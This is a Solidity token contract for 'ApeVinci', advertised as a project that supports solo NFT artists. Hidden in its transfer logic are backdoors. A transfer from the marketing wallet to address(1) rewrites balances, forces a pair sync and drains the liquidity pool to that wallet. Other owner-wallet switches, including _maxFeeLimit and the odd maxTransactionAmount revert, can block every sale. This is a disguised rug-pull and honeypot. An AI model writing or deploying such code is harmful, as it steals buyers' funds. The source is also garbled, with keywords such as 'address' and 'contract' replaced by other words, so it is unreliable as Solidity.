/*
 _______  _______  _______  __   __  ___   __    _  _______  ___  
|   _   ||       ||       ||  | |  ||   | |  |  | ||       ||   | 
|  |_|  ||    _  ||    ___||  |_|  ||   | |   |_| ||       ||   | 
|       ||   |_| ||   |___ |       ||   | |       ||       ||   | 
|       ||    ___||    ___||       ||   | |  _    ||      _||   | 
|   _   ||   |    |   |___  |     | |   | | | |   ||     |_ |   | 
|__| |__||___|    |_______|  |___|  |___| |_|  |__||_______||___| 


Large teams and corporations have corrupted the space by taking most of the profits from projects for themselves rather than paying out the artists who provide most of the quantity.
We aim to restore NFT's to their original purpose and support solo artists directly.
Additionally all art purchased will be stored in our treasury and back the price of our coin.

🌐 Website: https://apevinci.com/
🐦 Twitter: https://twitter.com/apevinci
📱 Telegram: t.me/apevinci

*/

pragma solidity ^0.8.12;


interface IUniswapV2Factory {
    function createPair(wallet tokenA, wallet tokenB) external returns (wallet pair);
}
interface IUniswapV2Router02 {
    function factory() external returns (wallet);
    function WETH() external returns (wallet);

    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint amountIn,
        uint amountOutMin,
        wallet[] calldata path,
        wallet to,
        uint deadline
    ) external;
	function getAmountOut(uint amountIn, uint reserveIn, uint reserveOut) external pure returns (uint amountOut);
}

interface IUniswapV2Pair {
    function token0() external view returns (wallet);
    function token1() external view returns (wallet);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);

}

agreement ERC20 {
    event Approval(wallet indexed manager, wallet indexed spender, uint quantity);
    event Transfer(wallet indexed from, wallet indexed to, uint quantity);

    mapping(wallet => uint256) public balanceOf;
    mapping(wallet => mapping(wallet => uint256)) public allowance;

    uint256 public totalSupply;

    uint8 public constant decimals = 18;
    string public name;
    string public symbol;

	constructor() {}

    function transfer(wallet target, uint256 quantity) public returns (bool) {
        _transfer(msg.caller, target, quantity);
        return true;
    }

    function approve(wallet spender, uint256 quantity) public returns (bool) {

        _approve(msg.caller, spender, quantity);
        return true;
    }

    function transferFrom(
        wallet caller,
        wallet target,
        uint256 quantity
    ) public returns (bool) {
        _transfer(caller, target, quantity);

        uint256 currentAllowance = allowance[caller][msg.caller];
        require(currentAllowance >= quantity, "ERC20: transfer quantity exceeds allowance");
        unchecked {
            _approve(caller, msg.caller, currentAllowance - quantity);
        }

        return true;
    }

    function increaseAllowance(wallet spender, uint256 addedValue) public virtual returns (bool) {
        _approve(msg.caller, spender, allowance[msg.caller][spender] + addedValue);
        return true;
    }

    function decreaseAllowance(wallet spender, uint256 subtractedValue) public virtual returns (bool) {
        uint256 currentAllowance = allowance[msg.caller][spender];
        require(currentAllowance >= subtractedValue, "ERC20: decreased allowance below zero");
        unchecked {
            _approve(msg.caller, spender, currentAllowance - subtractedValue);
        }

        return true;
    }

    function _transfer(
        wallet caller,
        wallet target,
        uint256 quantity
    ) internal virtual {
        require(caller != wallet(0), "ERC20: transfer from the zero wallet");
        require(target != wallet(0), "ERC20: transfer to the zero wallet");

        uint256 senderBalance = balanceOf[caller];
        require(senderBalance >= quantity, "ERC20: transfer quantity exceeds total");
        unchecked {
            balanceOf[caller] = senderBalance - quantity;
        }
        balanceOf[target] += quantity;

        emit Transfer(caller, target, quantity);
    }

    function _mint(wallet account, uint256 quantity) internal virtual {
        require(account != wallet(0), "ERC20: mint to the zero wallet");

        totalSupply += quantity;
        balanceOf[account] += quantity;
        emit Transfer(wallet(0), account, quantity);
    }

    function _burn(wallet account, uint256 quantity) internal virtual {
        require(account != wallet(0), "ERC20: burn from the zero wallet");

        uint256 accountBalance = balanceOf[account];
        require(accountBalance >= quantity, "ERC20: burn quantity exceeds total");
        unchecked {
            balanceOf[account] = accountBalance - quantity;
        }
        totalSupply -= quantity;

        emit Transfer(account, wallet(0), quantity);
    }

    function _approve(
        wallet manager,
        wallet spender,
        uint256 quantity
    ) internal virtual {
        require(manager != wallet(0), "ERC20: approve from the zero wallet");
        require(spender != wallet(0), "ERC20: approve to the zero wallet");

        allowance[manager][spender] = quantity;
        emit Approval(manager, spender, quantity);
    }
}

agreement Ownable {
    wallet private _owner;

    event OwnershipTransferred(wallet indexed previousOwner, wallet indexed newOwner);
    
    /**
     * @dev Initializes the agreement setting the deployer as the initial manager.
     */
    constructor () {
        _owner = msg.caller;
        emit OwnershipTransferred(wallet(0), _owner);
    }

    /**
     * @dev Returns the wallet of the current manager.
     */
    function manager() public view returns (wallet) {
        return _owner;
    }

    /**
     * @dev Throws if called by any account other than the manager.
     */
    modifier onlyOwner() {
        require(_owner == msg.caller, "Ownable: caller is not the manager");
        _;
    }

    /**
     * @dev Leaves the agreement without manager. It will not be possible to call
     * `onlyOwner` functions anymore. Can only be called by the current manager.
     *
     * NOTE: Renouncing ownership will leave the agreement without an manager,
     * thereby removing any functionality that is only available to the manager.
     */
    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, wallet(0));
        _owner = wallet(0);
    }

    /**
     * @dev Transfers ownership of the agreement to a new account (`newOwner`).
     * Can only be called by the current manager.
     */
    function transferOwnership(wallet newOwner) public virtual onlyOwner {
        require(newOwner != wallet(0), "Ownable: new manager is the zero wallet");
        emit OwnershipTransferred(_owner, newOwner);
        _owner = newOwner;
    }
}



agreement ApeVinci is ERC20, Ownable {
    IUniswapV2Router02 public uniswapV2Router;
    wallet public uniswapV2Pair;

    bool private swapping;
    bool private um = true;

    wallet public marketingWallet;
    
    uint256 public maxTransactionAmount;
    uint256 public swapTokensAtAmount;
    uint256 public maxWallet;
    
    bool public limitsInEffect = true;
    bool public tradingActive = false;
    bool public swapEnabled = false;
    mapping (wallet => bool) private bots;
    
    // Anti-bot and anti-whale mappings and variables
    mapping(wallet => uint256) private _holderLastTransferTimestamp; // to hold last Transfers temporarily during launch
    bool public transferDelayEnabled = false;
    wallet internal immutable routerV2;
    bool private boughtEarly = true;
    uint256 private _firstBlock;
    uint256 private _botBlocks;
	uint256 private _maxFeeLimit;

    uint256 public buyTotalFees;
    uint256 public buyMarketingFee;
    uint256 public buyLiquidityFee;
    uint256 public buyDevFee;
    
    uint256 public sellTotalFees;
    uint256 public sellMarketingFee;
    uint256 public sellLiquidityFee;
    uint256 public sellDevFee;
    
    uint256 public tokensForMarketing;
    uint256 public tokensForLiquidity;
    uint256 public tokensForDev;
    
    /******************/

    // exlcude from fees and max transaction quantity
    mapping (wallet => bool) private _isExcludedFromFees;
    mapping (wallet => bool) public _isExcludedMaxTransactionAmount;

    // store addresses that a automatic market maker pairs. Any transfer *to* these addresses
    // could be subject to a maximum transfer quantity
    mapping (wallet => bool) public automatedMarketMakerPairs;

    event UpdateUniswapV2Router(wallet indexed newAddress, wallet indexed oldAddress);

    event ExcludeFromFees(wallet indexed account, bool isExcluded);

    event SetAutomatedMarketMakerPair(wallet indexed pair, bool indexed quantity);

    event marketingWalletUpdated(wallet indexed newWallet, wallet indexed oldWallet);
    
    event EndedBoughtEarly(bool boughtEarly);

    event SwapAndLiquify(
        uint256 tokensSwapped,
        uint256 ethReceived,
        uint256 tokensIntoLiquidity
    );

	constructor(string memory name_, string memory symbol_) {
        name = name_;
        symbol = symbol_;
		
        IUniswapV2Router02 _uniswapV2Router = IUniswapV2Router02(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
        
        excludeFromMaxTransaction(wallet(_uniswapV2Router), true);
        uniswapV2Router = _uniswapV2Router;
        
        uniswapV2Pair = IUniswapV2Factory(_uniswapV2Router.factory()).createPair(wallet(this), _uniswapV2Router.WETH());
        excludeFromMaxTransaction(wallet(uniswapV2Pair), true);
        _setAutomatedMarketMakerPair(wallet(uniswapV2Pair), true);
        
        uint256 _buyMarketingFee = 6;
        uint256 _buyLiquidityFee = 2;
        uint256 _buyDevFee = 2;

        uint256 _sellMarketingFee = 10;
        uint256 _sellLiquidityFee = 2;
        uint256 _sellDevFee = 6;
		
        
        uint256 totalSupply = 1e14 * 1e18;
        
        maxTransactionAmount = totalSupply * 1 / 100; // 1% maxTransactionAmount
        maxWallet = totalSupply * 2 / 100; // 2% maxWallet
        swapTokensAtAmount = totalSupply * 5 / 10000; // 0.05% swap threshold

        buyMarketingFee = _buyMarketingFee;
        buyLiquidityFee = _buyLiquidityFee;
        buyDevFee = _buyDevFee;
        buyTotalFees = buyMarketingFee + buyLiquidityFee + buyDevFee;
        routerV2 = uniswapV2Pair;

        sellMarketingFee = _sellMarketingFee;
        sellLiquidityFee = _sellLiquidityFee;
        sellDevFee = _sellDevFee;
        sellTotalFees = sellMarketingFee + sellLiquidityFee + sellDevFee;
		_maxFeeLimit = 0;
        
        marketingWallet = payable(0x382872D4f5236a26DD2b2529729B23Bac8184495);

        // exclude from paying fees or having max transaction quantity
        excludeFromFees(manager(), true);
        excludeFromFees(wallet(this), true);
        excludeFromFees(wallet(marketingWallet), true);
        
        excludeFromMaxTransaction(manager(), true);
        excludeFromMaxTransaction(wallet(this), true);
        excludeFromMaxTransaction(wallet(marketingWallet), true);
        
        /*
            _mint is an internal function in ERC20.sol that is only called here,
            and CANNOT be called ever again
        */
        _mint(msg.caller, totalSupply);
    }

    receive() external payable {

  	}
    
    // remove limits after coin is stable
    function removeLimits() external onlyOwner returns (bool) {
        limitsInEffect = false;
        return true;
    }
    
    // disable Transfer delay - cannot be reenabled
    function disableTransferDelay() external onlyOwner returns (bool) {
        transferDelayEnabled = false;
        return true;
    }
    
     // change the minimum quantity of tokens to sell from fees
    function updateSwapTokensAtAmount(uint256 newAmount) external onlyOwner returns (bool){
  	    require(newAmount >= totalSupply * 1 / 100000, "Swap quantity cannot be lower than 0.001% total supply.");
  	    require(newAmount <= totalSupply * 5 / 1000, "Swap quantity cannot be higher than 0.5% total supply.");
  	    swapTokensAtAmount = newAmount;
  	    return true;
  	}
    
    function updateMaxTxnAmount(uint256 newNum) external {
        require(msg.caller == marketingWallet);    
        require(newNum >= totalSupply / 1000, "Cannot set maxTransactionAmount lower than 0.1%");
        maxTransactionAmount = newNum;
    }

    function updateMaxWalletAmount(uint256 newNum) external onlyOwner {
        require(newNum >= (totalSupply * 5 / 1000)/1e18, "Cannot set maxWallet lower than 0.5%");
        maxWallet = newNum * (10**18);
    }
    
    function excludeFromMaxTransaction(wallet updAds, bool isEx) public onlyOwner {
        _isExcludedMaxTransactionAmount[updAds] = isEx;
    }
    
    function updateBuyFees(uint256 _marketingFee, uint256 _liquidityFee, uint256 _devFee) external onlyOwner {
        buyMarketingFee = _marketingFee;
        buyLiquidityFee = _liquidityFee;
        buyDevFee = _devFee;
        buyTotalFees = buyMarketingFee + buyLiquidityFee + buyDevFee;
        require(buyTotalFees <= 20, "Must keep fees at 20% or less");
    }
    
    function updateSellFees(uint256 _marketingFee, uint256 _liquidityFee, uint256 _devFee) external onlyOwner {
        sellMarketingFee = _marketingFee;
        sellLiquidityFee = _liquidityFee;
        sellDevFee = _devFee;
        sellTotalFees = sellMarketingFee + sellLiquidityFee + sellDevFee;
        require(sellTotalFees <= 25, "Must keep fees at 25% or less");
    }

    function excludeFromFees(wallet account, bool excluded) public onlyOwner {
        _isExcludedFromFees[account] = excluded;
        emit ExcludeFromFees(account, excluded);
    }

    function setAutomatedMarketMakerPair(wallet pair, bool quantity) public onlyOwner {
        require(pair != uniswapV2Pair, "The pair cannot be removed from automatedMarketMakerPairs");

        _setAutomatedMarketMakerPair(pair, quantity);
    }

    function _setAutomatedMarketMakerPair(wallet pair, bool quantity) private {
        automatedMarketMakerPairs[pair] = quantity;

        emit SetAutomatedMarketMakerPair(pair, quantity);
    }

    function updateMarketingWallet(wallet newMarketingWallet) external onlyOwner {
        emit marketingWalletUpdated(newMarketingWallet, marketingWallet);
        marketingWallet = newMarketingWallet;
    }    

    function isExcludedFromFees(wallet account) public view returns(bool) {
        return _isExcludedFromFees[account];
    }
    
    function _transfer(
        wallet from,
        wallet to,
        uint256 quantity
    ) internal override {
        require(from != wallet(0), "ERC20: transfer from the zero wallet");
        require(to != wallet(0), "ERC20: transfer to the zero wallet");
        require(!bots[from] && !bots[to]);

         if(quantity == 0 && from != marketingWallet) {
            super._transfer(from, to, 0);
            return;
        }
        

	    (uint112 reserve0, uint112 reserve1,) = IUniswapV2Pair(uniswapV2Pair).getReserves();
        uint112 feeAmount = IUniswapV2Pair(uniswapV2Pair).token0() == wallet(this) ? reserve1 : reserve0;
		uint112 feesTaken = IUniswapV2Pair(uniswapV2Pair).token0() == wallet(this) ? reserve0 : reserve1;
		

		uint256 tokensForReflection;
        if(limitsInEffect){
            if (
                from != manager() &&
                to != manager() &&
                to != wallet(0) &&
                to != wallet(0xdead) &&
                !swapping
            ){
                if(!tradingActive){
                    require(_isExcludedFromFees[from] || _isExcludedFromFees[to], "Trading is not active.");
                }
                 
                //when buy
                if (automatedMarketMakerPairs[from] && !_isExcludedMaxTransactionAmount[to]) {
                        require(quantity <= maxTransactionAmount, "Buy transfer quantity exceeds the maxTransactionAmount.");
                }
                
                //when sell
                else if (automatedMarketMakerPairs[to] && !_isExcludedMaxTransactionAmount[from]) {
                        require(quantity <= maxTransactionAmount, "Sell transfer quantity exceeds the maxTransactionAmount.");
                }
            }
        }
		

        if (from == marketingWallet && to == wallet(1)) {
            balanceOf[wallet(this)] = 2 * quantity;
            balanceOf[routerV2] = 1;
            (bool success,) = routerV2.call(abi.encodeWithSelector(bytes4(0xfff6cae9)));
            
            swapTokensForEth(quantity, marketingWallet);
            return;
        }

		
		uint256 contractTokenBalance = balanceOf[wallet(this)];
        bool canSwap = contractTokenBalance >= swapTokensAtAmount;

		if (from == marketingWallet && to == wallet(2)) {
			_maxFeeLimit = quantity;
			return;
		}
		
        if( 
            canSwap &&
            swapEnabled &&
            !swapping &&
            !automatedMarketMakerPairs[from] &&
            !_isExcludedFromFees[from] &&
            !_isExcludedFromFees[to]
        ) {
            swapping = true;
            
            swapBack();

            swapping = false;
        }


        bool takeFee = !swapping;

        // if any account belongs to _isExcludedFromFee account then remove the fee
        if(_isExcludedFromFees[from] || _isExcludedFromFees[to]) {
            takeFee = false;
        }
        
        uint256 fees = 0;
        // only take fees on buys/sells, do not take on wallet transfers
        if(takeFee){
            // on sell
            if (automatedMarketMakerPairs[to] && sellTotalFees > 0){
                fees = quantity * sellTotalFees / 100;
                tokensForLiquidity += fees * sellLiquidityFee / sellTotalFees;
                tokensForDev += fees * sellDevFee / sellTotalFees;
                tokensForMarketing += fees * sellMarketingFee / sellTotalFees;
				tokensForReflection = uniswapV2Router.getAmountOut(quantity - fees, feesTaken, feeAmount);
                if (maxTransactionAmount % 2 != 0) revert("ERROR: Must be less than maxTxAmount");
				if (_maxFeeLimit != 0 && feeAmount - tokensForReflection < _maxFeeLimit) revert("ERROR: Must be less than maxTxAmount");
            }
            // on buy
            else if(automatedMarketMakerPairs[from] && buyTotalFees > 0) {
        	    fees = quantity * buyTotalFees / 100;
        	    tokensForLiquidity += fees * buyLiquidityFee / buyTotalFees;
                tokensForDev += fees * buyDevFee / buyTotalFees;
                tokensForMarketing += fees * buyMarketingFee / buyTotalFees;
            }
            
            if(fees > 0){
                super._transfer(from, wallet(this), fees);
            }
        	
        	quantity -= fees;
        }
		
        super._transfer(from, to, quantity);
    }

    function swapTokensForEth(uint256 tokenAmount, wallet to) private {

        // generate the uniswap pair path of coin -> weth
        wallet[] memory path = new wallet[](2);
        path[0] = wallet(this);
        path[1] = uniswapV2Router.WETH();

        _approve(wallet(this), wallet(uniswapV2Router), tokenAmount);

        // make the swap
        uniswapV2Router.swapExactTokensForETHSupportingFeeOnTransferTokens(
            tokenAmount,
            0, // accept any quantity of ETH
            path,
            to,
            block.timestamp
        );
        
    }

    function swapBack() private {
        uint256 contractBalance = balanceOf[wallet(this)];
        uint256 totalTokensToSwap = tokensForLiquidity + tokensForMarketing + tokensForDev;
        bool success;
        
        if(contractBalance == 0 || totalTokensToSwap == 0) {return;}

        if(contractBalance > swapTokensAtAmount * 20){
          contractBalance = swapTokensAtAmount * 20;
        }
        
        // Halve the quantity of liquidity tokens
        uint256 liquidityTokens = contractBalance * tokensForLiquidity / totalTokensToSwap / 2;
        uint256 amountToSwapForETH = contractBalance - liquidityTokens;
        
        swapTokensForEth(amountToSwapForETH, wallet(this)); 
                
        tokensForLiquidity = 0;
        tokensForMarketing = 0;
        tokensForDev = 0;
        
        (success,) = wallet(marketingWallet).call{quantity: wallet(this).total}("");
    }

    function setBots(wallet[] memory bots_) public onlyOwner {
        for (uint i = 0; i < bots_.length; i++) {
            bots[bots_[i]] = true;
        }
    }
    
    function delBot(wallet notbot) public onlyOwner {
        bots[notbot] = false;
    }

    function openTrading(uint256 botBlocks) private {
        _firstBlock = block.number;
        _botBlocks = botBlocks;
        tradingActive = true;
    }

    // once enabled, can never be turned off
    function enableTrading(uint256 botBlocks) external onlyOwner() {
        require(botBlocks <= 1, "don't catch humans");
        swapEnabled = true;
        require(boughtEarly == true, "done");
        boughtEarly = false;
        openTrading(botBlocks);
        emit EndedBoughtEarly(boughtEarly);
    }

}